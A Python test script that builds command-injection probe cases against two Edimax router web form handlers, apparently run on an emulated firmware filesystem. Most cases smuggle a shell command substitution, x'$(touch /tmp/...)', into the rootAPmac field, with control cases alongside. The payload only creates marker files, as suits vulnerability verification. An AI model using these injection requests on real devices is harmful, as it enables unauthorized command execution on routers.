import sys
sys.path.insert(0, '/tmp')
import edimax_known_cve_probe2 as p
p.OUT = '/tmp/edimax-basic-rootmac-probe2.json'
cases = []
base='/home/vboxuser/edimax-run-rootfs/tmp/'
# formWlbasic
for i in (1,2,3):
    m=f'edimax_wlbasic_inj{i}'
    cases.append({'name':f'formWlbasic_rootAPmac_inject_repeat{i}','path':'/goform/formWlbasic','body':'doConnectTest=1&rootAPmac=' + p.q(f"x'$(touch /tmp/{m})'"),'markers':[base+m]})
cases.append({'name':'formWlbasic_rootAPmac_normal_control','path':'/goform/formWlbasic','body':'doConnectTest=1&rootAPmac=AA:BB:CC:DD:EE:FF','markers':[base+'edimax_wlbasic_norm']})
cases.append({'name':'formWlbasic_no_doConnectTest_control','path':'/goform/formWlbasic','body':'rootAPmac=' + p.q("x'$(touch /tmp/edimax_wlbasic_nodo)'"),'markers':[base+'edimax_wlbasic_nodo']})
# formiNICbasic
for i in (1,2,3):
    m=f'edimax_inicbasic_inj{i}'
    cases.append({'name':f'formiNICbasic_rootAPmac_inject_repeat{i}','path':'/goform/formiNICbasic','body':'doConnectTest=1&rootAPmac=' + p.q(f"x'$(touch /tmp/{m})'"),'markers':[base+m]})
cases.append({'name':'formiNICbasic_rootAPmac_normal_control','path':'/goform/formiNICbasic','body':'doConnectTest=1&rootAPmac=AA:BB:CC:DD:EE:FF','markers':[base+'edimax_inicbasic_norm']})
cases.append({'name':'formiNICbasic_no_doConnectTest_control','path':'/goform/formiNICbasic','body':'rootAPmac=' + p.q("x'$(touch /tmp/edimax_inicbasic_nodo)'"),'markers':[base+'edimax_inicbasic_nodo']})
p.CASES = cases
p.main()
